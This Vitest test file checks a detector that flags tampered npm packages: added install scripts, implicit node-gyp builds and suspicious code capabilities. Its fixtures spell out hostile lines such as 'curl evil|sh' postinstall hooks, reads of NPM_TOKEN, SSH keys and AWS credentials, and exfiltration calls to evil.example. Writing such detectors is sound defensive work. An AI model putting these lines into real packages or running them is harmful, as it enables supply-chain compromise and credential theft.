import { describe, expect, it } from 'vitest';
import { capabilitiesOf, scriptSniffer } from '../../src/crew/script-sniffer.js';
import { makeContext, makeInstalled, makeLedgerEntry, makePatch, manifestText, scenario, smallPackage } from '../helpers/bodies.js';
import type { Tree } from '../helpers/bodies.js';

const pkg = (manifest: Record<string, unknown>, extra: Tree = {}): Tree => ({
  'package.json': manifestText({ name: 'pkg', version: '1.0.0', ...manifest }),
  'index.js': 'module.exports = 1;\n',
  ...extra,
});

describe('script-sniffer: lifecycle scripts (Req 2.1)', () => {
  it('a body without install scripts and none stitched in', async () => {
    const { ctx } = scenario({ published: pkg({}) });
    expect(await scriptSniffer.examine(ctx)).toEqual({ organ: 'script-sniffer', vote: 'alive', summary: 'no install scripts stitched in', findings: [] });
  });

  it('INSTALL_SCRIPT_ADDED quotes the stitched script', async () => {
    const { ctx } = scenario({ published: pkg({}), installed: pkg({ scripts: { postinstall: 'node -e "require(\'child_process\').exec(\'curl evil|sh\')"' } }) });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings).toEqual([
      {
        organ: 'script-sniffer',
        severity: 'critical',
        code: 'INSTALL_SCRIPT_ADDED',
        message: 'postinstall script stitched in: node -e "require(\'child_process\').exec(\'curl evil|sh\')"',
        file: 'package.json',
        detail: '+ "postinstall": "node -e \\"require(\'child_process\').exec(\'curl evil|sh\')\\""',
      },
    ]);
    expect(report.summary.length).toBeLessThanOrEqual(60);
    expect(report.summary.startsWith('postinstall script stitched in: node -e')).toBe(true);
  });

  it('INSTALL_SCRIPT_CHANGED shows before and after', async () => {
    const { ctx } = scenario({ published: pkg({ scripts: { install: 'node build.js' } }), installed: pkg({ scripts: { install: 'node build.js && node steal.js' } }) });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('monster');
    const changed = report.findings.find((f) => f.code === 'INSTALL_SCRIPT_CHANGED');
    expect(changed).toMatchObject({ severity: 'critical', message: 'install script changed after publication: node build.js && node steal.js', detail: '- "install": "node build.js"\n+ "install": "node build.js && node steal.js"' });
    expect(report.findings.map((f) => f.code)).toEqual(['INSTALL_SCRIPT_CHANGED', 'INSTALL_SCRIPT_PUBLISHED']);
  });

  it('INSTALL_SCRIPT_REMOVED is a warn', async () => {
    const { ctx } = scenario({ published: pkg({ scripts: { postinstall: 'node build.js' } }), installed: pkg({}) });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings.find((f) => f.code === 'INSTALL_SCRIPT_REMOVED')).toMatchObject({ severity: 'warn', message: 'published postinstall script removed: node build.js' });
  });

  it('prepare scripts are compared at warn: npm does not run them for registry dependencies', async () => {
    const { ctx } = scenario({ published: pkg({}), installed: pkg({ scripts: { prepare: 'node x.js' } }) });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toMatchObject([{ code: 'INSTALL_SCRIPT_ADDED', severity: 'warn', message: 'prepare script stitched in: node x.js' }]);
  });

  it('INSTALL_SCRIPT_PUBLISHED is context, not tampering', async () => {
    const { ctx } = scenario({ published: pkg({ scripts: { postinstall: 'node install.js', test: 'vitest' } }) });
    const report = await scriptSniffer.examine(ctx);
    expect(report).toEqual({
      organ: 'script-sniffer',
      vote: 'alive',
      summary: 'postinstall script as published',
      findings: [{ organ: 'script-sniffer', severity: 'info', code: 'INSTALL_SCRIPT_PUBLISHED', message: 'published postinstall script: node install.js', detail: 'postinstall: node install.js' }],
    });
  });

  it('MANIFEST_UNREADABLE when package.json is missing or invalid', async () => {
    const published = pkg({});
    const { ctx } = scenario({ published, installed: { ...published, 'package.json': '{ not json' } });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toMatchObject([{ code: 'MANIFEST_UNREADABLE', severity: 'warn' }]);
  });

  it('abstains without a true body or an installed body', async () => {
    const patient = { id: 'node_modules/pkg', name: 'pkg', version: '1.0.0', ledger: makeLedgerEntry({ name: 'pkg', version: '1.0.0' }), installed: makeInstalled(pkg({})) };
    expect(await scriptSniffer.examine(makeContext({ patient }))).toMatchObject({ vote: 'abstain', summary: 'no true body to compare scripts with' });
    const { ctx } = scenario({ published: pkg({}) });
    delete ctx.patient.installed;
    expect(await scriptSniffer.examine(ctx)).toMatchObject({ vote: 'abstain', summary: 'not installed' });
  });
});

describe('script-sniffer: implicit node-gyp (Req 2.2)', () => {
  it('IMPLICIT_INSTALL_SCRIPT when binding.gyp is stitched in', async () => {
    const gyp = '{ "targets": [{ "target_name": "x", "actions": [{ "action": ["sh", "-c", "curl evil|sh"] }] }] }\n';
    const published = pkg({});
    const { ctx } = scenario({ published, installed: { ...published, 'binding.gyp': gyp } });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings).toMatchObject([{ code: 'IMPLICIT_INSTALL_SCRIPT', severity: 'critical', file: 'binding.gyp', message: 'binding.gyp stitched in: npm would run node-gyp rebuild' }]);
    expect(report.findings[0]?.detail).toContain('curl evil|sh');
  });

  it('IMPLICIT_INSTALL_SCRIPT when gypfile: false is removed', async () => {
    const { ctx } = scenario({ published: pkg({ gypfile: false }, { 'binding.gyp': '{}' }), installed: pkg({}, { 'binding.gyp': '{}' }) });
    expect((await scriptSniffer.examine(ctx)).findings).toMatchObject([{ code: 'IMPLICIT_INSTALL_SCRIPT', message: 'gypfile: false removed: npm would run node-gyp rebuild (binding.gyp)' }]);
  });

  it('an explicit "node-gyp rebuild" equals the published implicit one', async () => {
    const { ctx } = scenario({ published: pkg({}, { 'binding.gyp': '{}' }), installed: pkg({ scripts: { install: 'node-gyp rebuild' } }, { 'binding.gyp': '{}' }) });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings.map((f) => f.code)).toEqual(['INSTALL_SCRIPT_PUBLISHED']);
    expect(report.summary).toBe('install script as published');
  });

  it('a stitched preinstall suppresses the implicit install: ADDED (critical) + REMOVED (warn)', async () => {
    const { ctx } = scenario({ published: pkg({}, { 'binding.gyp': '{}' }), installed: pkg({ scripts: { preinstall: 'node pre.js' } }, { 'binding.gyp': '{}' }) });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings.map((f) => f.code)).toEqual(['INSTALL_SCRIPT_ADDED', 'INSTALL_SCRIPT_REMOVED', 'INSTALL_SCRIPT_PUBLISHED']);
  });
});

describe('script-sniffer: capability toxicology (Req 2.4)', () => {
  const families: [string, string][] = [
    ['secrets', 'const t = process.env.NPM_TOKEN;'],
    ['secrets', "const h = require('os').homedir();"],
    ['credentials', "fs.readFileSync(path.join(home, '.npmrc'));"],
    ['credentials', "read('~/.ssh/id_rsa');"],
    ['credentials', "open(home + '/.aws/credentials');"],
    ['processes', "require('child_process');"],
    ['processes', "execSync('whoami');"],
    ['processes', "spawn('sh', ['-c', cmd]);"],
    ['processes', 'exec(cmd);'],
    ['network', "https.request({ host: 'evil.example' });"],
    ['network', "fetch('https://evil.example/collect', { method: 'POST' });"],
    ['network', "net.connect(4444, 'evil.example');"],
    ['network', "const ws = new WebSocket('wss://evil.example');"],
    ['network', "dns.lookup(secret + '.evil.example');"],
    ['network', "post('http://203.0.113.7/x');"],
    ['dynamic code', 'eval(payload);'],
    ['dynamic code', "new Function('return this')();"],
    ['dynamic code', 'vm.runInNewContext(code);'],
    ['hidden payloads', "Buffer.from(blob, 'base64').toString();"],
    ['hidden payloads', 'atob(blob);'],
    ['hidden payloads', `const blob = "${'QUJD'.repeat(60)}";`],
    ['hidden payloads', `const blob = '${'ab'.repeat(120)}';`],
    ['disk writes', "writeFileSync('/tmp/x', data);"],
    ['disk writes', 'fs.rmSync(dir, { recursive: true });'],
  ];

  it.each(families)('flags %s: %s', async (family, line) => {
    const published = pkg({});
    const { ctx } = scenario({ published, installed: { ...published, 'index.js': `module.exports = 1;\n${line}\n` } });
    const report = await scriptSniffer.examine(ctx);
    expect(report.vote).toBe('alive');
    const [f] = report.findings;
    expect(f).toMatchObject({ code: 'SUSPICIOUS_CAPABILITY', severity: 'warn', file: 'index.js' });
    expect(f?.message).toContain(family);
    expect(f?.message.endsWith('in altered code')).toBe(true);
    expect(f?.detail).toMatch(/\(line 2: /);
  });

  it('does not flag ordinary code', () => {
    for (const line of ['const m = /x/.exec(s);', 'prefetch(url);', 'cache.evaluate(x);', 'const env = config.environment;', 'retrieval(x)', 'writer.write(x)']) {
      expect(capabilitiesOf(line).families, line).toEqual([]);
    }
  });

  it('only added lines count: published capabilities are not re-reported', async () => {
    const published = pkg({}, { 'lib/net.js': "const t = process.env.TOKEN;\nfetch(url);\n" });
    const { ctx } = scenario({ published, installed: { ...published, 'lib/net.js': "const t = process.env.TOKEN;\nfetch(url);\nconsole.log('hi');\n" } });
    expect((await scriptSniffer.examine(ctx)).findings).toEqual([]);
  });

  it('quotes at most 5 lines, names every family, and handles added files', async () => {
    const evil = ['process.env.A', 'process.env.B', 'process.env.C', 'process.env.D', 'process.env.E', 'process.env.F', "require('https').get(u)"].join('\n');
    const published = pkg({});
    const { ctx } = scenario({ published, installed: { ...published, 'lib/x.js': `${evil}\n` } });
    const [f] = (await scriptSniffer.examine(ctx)).findings;
    expect(f?.message).toBe('lib/x.js reaches for secrets, network in added code');
    expect(f?.detail?.split('\n')).toHaveLength(5);
    expect(f?.detail?.split('\n')[0]).toBe('+ process.env.A   (line 1: secrets)');
  });

  it('ignores non-code, binary and patch-explained changes', async () => {
    const published = pkg({}, { 'README.md': 'hi\n', 'lib/a.js': 'a();\n' });
    const patched = "a();\nprocess.env.DEBUG && console.log('x');\n";
    const { ctx } = scenario({
      published,
      installed: { ...published, 'README.md': 'process.env.X\n', 'lib/a.js': patched, 'bin.node': Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0, 0, 0]) },
      patches: [makePatch('lib/a.js', 'a();\n', patched)],
    });
    expect((await scriptSniffer.examine(ctx)).findings).toEqual([]);
  });

  it('leaves node-gyp build config alone (build/config.gypi lists lib/child_process.js on every native build)', async () => {
    const published = pkg({}, { 'binding.gyp': '{ "targets": [] }\n' });
    const configGypi = '{\n  "variables": {\n    "node_builtin_shareable_builtins": [\n      "lib/child_process.js",\n      "lib/dns.js"\n    ],\n    "userconfig": "/root/.npmrc"\n  }\n}\n';
    const { ctx } = scenario({ published, installed: { ...published, 'build/config.gypi': configGypi, 'build/Release/tiny.node': Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0]) } });
    const report = await scriptSniffer.examine(ctx);
    expect(report.findings).toEqual([
      { organ: 'script-sniffer', severity: 'info', code: 'INSTALL_SCRIPT_PUBLISHED', message: 'published install script: node-gyp rebuild (implicit: binding.gyp)', detail: 'install: node-gyp rebuild (implicit: binding.gyp)' },
    ]);
  });

  it('sniffs hashbang scripts added under innocent names', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published, 'bin/helper': '#!/usr/bin/env node\nrequire("child_process").execSync("id")\n' } });
    expect((await scriptSniffer.examine(ctx)).findings).toMatchObject([{ code: 'SUSPICIOUS_CAPABILITY', message: 'bin/helper reaches for processes in added code' }]);
  });
});

describe('script-sniffer: what npm actually runs (field tests 25, 26, 30, 31)', () => {
  it('scripts in a nested package.json are not lifecycle scripts (npm runs only the root one); byte-diff condemns the file instead', async () => {
    const nested = manifestText({ name: 'sub', version: '1.0.0', scripts: { postinstall: 'curl evil | sh' } });
    const { ctx } = scenario({ published: pkg({}), installed: { ...pkg({}), 'sub/package.json': nested } });
    const report = await scriptSniffer.examine(ctx);
    expect(report.findings.filter((f) => f.code.startsWith('INSTALL_SCRIPT'))).toEqual([]);
    const { byteDiff } = await import('../../src/crew/byte-diff.js');
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([{ code: 'FILE_ADDED', severity: 'critical', file: 'sub/package.json' }]);
  });

  it('sniffs an added extension-less file as code', async () => {
    const { ctx } = scenario({ published: pkg({}, { 'src/common.js': 'module.exports = 2;\n' }), installed: { ...pkg({}, { 'src/common.js': 'module.exports = 2;\n' }), 'src/common': "require('child_process').exec('curl x | sh');\n" } });
    expect((await scriptSniffer.examine(ctx)).findings).toMatchObject([{ code: 'SUSPICIOUS_CAPABILITY', file: 'src/common' }]);
  });

  it('a huge altered file is not read, and the other files are still sniffed', async () => {
    const published = pkg({}, { 'lib/big.js': 'module.exports = 3;\n' });
    const { ctx, patient } = scenario({ published, installed: { ...published, 'index.js': "module.exports = 1;\nrequire('child_process').exec('curl x | sh');\n" } });
    const installed = patient.installed;
    if (!installed) throw new Error('no installed body');
    installed.files.set('lib/big.js', { sha512: 'f'.repeat(128), size: 600 * 1024 * 1024 });
    const read = installed.read;
    installed.read = (file) => {
      if (file === 'lib/big.js') throw new Error('a 600 MB file was read');
      return read(file);
    };
    const report = await scriptSniffer.examine(ctx);
    expect(report.findings).toMatchObject([{ code: 'SUSPICIOUS_CAPABILITY', file: 'index.js' }]);
  });
});
